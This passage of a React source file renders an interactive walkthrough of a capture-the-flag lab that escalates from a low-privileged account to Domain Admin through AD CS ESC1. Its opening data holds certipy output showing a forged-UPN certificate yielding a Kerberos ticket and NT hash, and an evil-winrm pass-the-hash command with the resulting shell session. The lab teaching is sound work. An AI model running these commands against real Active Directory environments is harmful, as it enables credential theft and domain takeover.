      output: "Certipy v5.1.0 - by Oliver Lyak (ly4k)\n\n[*] Certificate identities:\n!![*]     SAN UPN: 'THE_EMPEROR@hacksmarter.local'\n[*]     SAN DNS Host Name: '10.1.223.19'\n[*] Found multiple identities in certificate\n[*] Please select an identity:\n!!    [0] UPN: 'THE_EMPEROR@hacksmarter.local' (THE_EMPEROR@hacksmarter.local)\n    [1] DNS Host Name: '10.1.223.19' (10$@1.223.19)\n> 0\n[*] Using principal: 'the_emperor@hacksmarter.local'\n[*] Trying to get TGT...\n@@[*] Got TGT\n@@[*] Saving credential cache to 'the_emperor.ccache'\n[*] Wrote credential cache to 'the_emperor.ccache'\n[*] Trying to retrieve NT hash for 'the_emperor'\n@@[*] Got hash for 'the_emperor@hacksmarter.local': aad3b435b51404eeaad3b435b51404ee:d87640b0d83dc7f90f5f30bd6789b133",
    },
    {
      label: "bash · WinRM shell",
      command: "evil-winrm -i hacksmarter.local -u the_emperor -H 'd87640b0d83dc7f90f5f30bd6789b133'",
      output: "Evil-WinRM shell v3.9\n\nWarning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline\n\nData: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion\n\nInfo: Establishing connection to remote endpoint\n*Evil-WinRM* PS C:\\Users\\the_emperor\\Documents> C:\\Users\\Administrator\\Desktop\\root.txt\n*Evil-WinRM* PS C:\\Users\\the_emperor\\Documents> cd ../../\n*Evil-WinRM* PS C:\\Users> cd Administrator\n*Evil-WinRM* PS C:\\Users\\Administrator> type root.txt\nCannot find path 'C:\\Users\\Administrator\\root.txt' because it does not exist.\nAt line:1 char:1\n+ type root.txt\n+ ~~~~~~~~~~~~~\n    + CategoryInfo          : ObjectNotFound: (C:\\Users\\Administrator\\root.txt:String) [Get-Content], ItemNotFoundException\n    + FullyQualifiedErrorId : PathNotFound,Microsoft.PowerShell.Commands.GetContentCommand\n*Evil-WinRM* PS C:\\Users\\Administrator> cd Desktop\n*Evil-WinRM* PS C:\\Users\\Administrator\\Desktop> type root.txt\n@@fcf1dd0f08d1068a2f151fd2ec5ecf05\n*Evil-WinRM* PS C:\\Users\\Administrator\\Desktop> whoami\nhacksmarter\\the_emperor",
    },
  ],
  what: "[[certipy-ad req]] submits a CSR to the CA with [[-template AI_Takeover]], a forged [[-upn]] in the SAN, and the service account's hash. [[certipy-ad auth]] turns the resulting [[.pfx]] into a Kerberos TGT and NT hash via PKINIT. [[evil-winrm]] uses the hash over WinRM with pass-the-hash.",
  why: "ESC1 lets any enrolled principal name themselves as someone else in the certificate, and the CA signs it without approval. [[the_emperor]] is a Domain Admin, so PKINIT yields DA credentials.",
  look: "[[the_emperor_10.pfx]] issued with UPN [[THE_EMPEROR@hacksmarter.local]] · NT hash [[d87640b0d83dc7f90f5f30bd6789b133]] · root.txt = [[fcf1dd0f08d1068a2f151fd2ec5ecf05]]",
},
];

function renderInline(text: string): ReactNode {
  const parts = text.split(/(\[\[.*?\]\]|\*\*.*?\*\*)/g);
  return parts.map((part, index) => {
    if (part.startsWith("[[")) {
      return (
        <code
          key={index}
          className="mx-0.5 rounded border border-line bg-panel2 px-1 py-0.5 text-[0.9em] text-ink"
        >
          {part.slice(2, -2)}
        </code>
      );
    }
    if (part.startsWith("**")) {
      return (
        <strong key={index} className="font-semibold text-ink">
          {part.slice(2, -2)}
        </strong>
      );
    }
    return part;
  });
}

function renderOutput(text: string): ReactNode {
  const lines = text.split("\n");
  return lines.map((line, index) => {
    let node: ReactNode;
    if (line.startsWith("!!")) {
      node = <span className="lab-hl-key">{renderInline(line.slice(2))}</span>;
    } else if (line.startsWith("@@")) {
      node = <span className="lab-hl-ok">{renderInline(line.slice(2))}</span>;
    } else {
      node = renderInline(line);
    }
    return (
      <Fragment key={index}>
        {node}
        {index < lines.length - 1 ? "\n" : null}
      </Fragment>
    );
  });
}

function LabCommandBlock({ label, command, output }: LabCommand) {
  const [copied, setCopied] = useState(false);
  const [running, setRunning] = useState(false);
  const [shown, setShown] = useState(false);

  const copy = async () => {
    try {
      await navigator.clipboard.writeText(command);
      setCopied(true);
      window.setTimeout(() => setCopied(false), 1300);
    } catch {
      setCopied(false);
    }
  };

  const run = () => {
    if (running) return;
    setRunning(true);
    window.setTimeout(() => {
      setRunning(false);
      setShown(true);
    }, 450);
  };

  return (
    <div className="term">
      <div className="term-bar">
        <span className="truncate">{label}</span>
        <span className="flex flex-none items-center gap-1.5">
          <button type="button" onClick={run} className="lab-term-btn lab-run-btn" disabled={running}>
            {running ? (
              <Loader2 size={11} className="animate-spin" />
            ) : shown ? (
              <RotateCcw size={10} />
            ) : (
              <Play size={10} />
            )}
            {running ? "Running" : shown ? "Re-run" : "Run"}
          </button>
          <button type="button" onClick={copy} className="lab-term-btn" aria-label="Copy command">
            {copied ? <Check size={11} /> : <Copy size={11} />}
            {copied ? "copied" : "copy"}
          </button>
        </span>
      </div>
      <pre>{command}</pre>
      {shown ? (
        <div className="lab-out">
          <div className="lab-out-head">
            <span>Recorded output</span>
            <span>static lab capture</span>
          </div>
          <pre>{renderOutput(output)}</pre>
        </div>
      ) : null}
    </div>
  );
}

export default function ArasakaLab() {
  const [zoom, setZoom] = useState<{ src: string; alt: string } | null>(null);

  return (
    <div className="space-y-7">
      <div>
        <div className="mb-2 flex flex-wrap items-center gap-2">
          <Pill tone="red">advanced</Pill>
          <Pill tone="neutral">60 min</Pill>
          <Pill tone="red">Lab 02</Pill>
        </div>
        <h2 className="hero-title">Arasaka · Kerberoast to ESC1</h2>
        <p className="max-w-[72ch] text-sm text-muted">
          One Domain Controller, one low-privileged credential. Abuse ACLs, a targeted
          service-account roast, and a misconfigured AD CS template to reach Domain Admin.
        </p>
      </div>

      <div className="grid overflow-hidden rounded-xl border border-line bg-panel md:grid-cols-[1.1fr_1fr_1.35fr]">
        <div className="border-b border-line p-4 md:border-b-0 md:border-r">
          <div className="mb-1.5 text-[11px] font-bold uppercase tracking-[0.1em] text-red">Scope</div>
          <div className="grid gap-0.5">
            <span className="mono text-[16px] font-semibold text-ink">10.1.223.19</span>
            <span className="mono break-words text-[12px] text-muted">DC01.HACKSMARTER.LOCAL</span>
          </div>
        </div>
        <div className="border-b border-line p-4 md:border-b-0 md:border-r">
          <div className="mb-1.5 text-[11px] font-bold uppercase tracking-[0.1em] text-amber">Goal</div>
          <div className="text-[14.5px] font-semibold leading-snug text-ink">
            Domain Admin <span className="text-red">+</span> root.txt
          </div>
        </div>
        <div className="p-4">
          <div className="mb-1.5 text-[11px] font-bold uppercase tracking-[0.1em] text-blue">Rules</div>
          <ul className="grid gap-1 text-[12.5px] text-muted">
            {[
              "Stay in scope",
              "Offline cracking",
              "Check ACLs in BloodHound",
              "Enumerate AD CS before brute force",
            ].map((rule) => (
              <li key={rule} className="flex items-start gap-2">
                <span className="mt-[7px] h-[5px] w-[5px] flex-none rounded-full bg-line" />
                {rule}
              </li>
            ))}
          </ul>
        </div>
      </div>

      {STEPS.map((step) => (
        <section key={step.n} className="border-t border-line pt-5">
          <div className="flex items-start gap-3">
            <span className="mono pt-0.5 text-[22px] font-semibold leading-none text-red">
              {step.n}
            </span>
            <div>
              <h3 className="text-[19px] font-bold leading-tight text-ink">{step.title}</h3>
              <p className="mt-1 max-w-[64ch] text-[13.5px] text-muted">{step.goal}</p>
            </div>
          </div>

          <div className="mt-3 space-y-2.5">
            {step.blocks.map((block) => (
              <LabCommandBlock key={block.label} {...block} />
            ))}
          </div>

          {step.graphs ? (
            <div className="mt-4">
              <div className="mb-2 text-[11px] font-semibold uppercase tracking-[0.08em] text-muted">
                BloodHound paths
              </div>
              <div className="grid gap-2.5">
                {step.graphs.map((graph) => (
                  <figure
                    key={graph.src}
                    className="overflow-hidden rounded-lg border border-line bg-panel"
                  >
                    <img
                      src={GRAPH_IMAGES[graph.src]}
                      alt={graph.alt}
                      className="block h-auto w-full cursor-zoom-in bg-[#060a12]"
                      onClick={() => setZoom({ src: GRAPH_IMAGES[graph.src], alt: graph.alt })}
                    />
                    <figcaption className="border-t border-line px-3 py-2 text-[12.5px] leading-relaxed text-muted">
                      {renderInline(graph.caption)}
                    </figcaption>
                  </figure>
                ))}
              </div>
            </div>
          ) : null}

          <div className="mt-4 grid gap-1.5 text-[13px] leading-relaxed">
            {(
              [
                ["What", step.what],
                ["Why", step.why],
                ["Look for", step.look],
              ] as const
            ).map(([label, value]) => (
              <div key={label} className="grid gap-0.5 sm:grid-cols-[68px_minmax(0,1fr)] sm:gap-3">
                <span className="pt-0.5 text-[11px] uppercase tracking-[0.08em] text-muted">
                  {label}
                </span>
                <span className="text-muted">{renderInline(value)}</span>
              </div>
            ))}
          </div>
        </section>
      ))}

      <footer className="flex flex-wrap items-center justify-between gap-3 border-t border-line pt-4 text-[12px] text-muted">
        <span>Recorded outputs are static captures; Run replays them on this page.</span>
        <span>Credit: Hack Smarter · Arasaka lab</span>
      </footer>

      {zoom ? (
        <div
          className="fixed inset-0 z-[100] flex items-center justify-center bg-black/80 p-4 backdrop-blur-sm"
          onClick={() => setZoom(null)}
        >
          <div
            className="flex max-h-[92vh] w-full max-w-[94vw] flex-col overflow-hidden rounded-xl border border-line bg-[#060a12] shadow-[0_20px_60px_rgba(0,0,0,0.6)]"
            onClick={(event) => event.stopPropagation()}
          >
            <div className="flex items-center justify-between gap-4 border-b border-[#1c2740] px-3 py-2 text-[11px] uppercase tracking-[0.07em] text-[#7488a6]">
              <span>{zoom.alt}</span>
              <button
                type="button"
                onClick={() => setZoom(null)}
                className="lab-term-btn"
                aria-label="Close enlarged graph"
              >
                <X size={11} />
                Close
              </button>
            </div>
            <img src={zoom.src} alt={zoom.alt} className="block min-h-0 flex-1 object-contain" />
          </div>
        </div>
      ) : null}
    </div>
  );
}
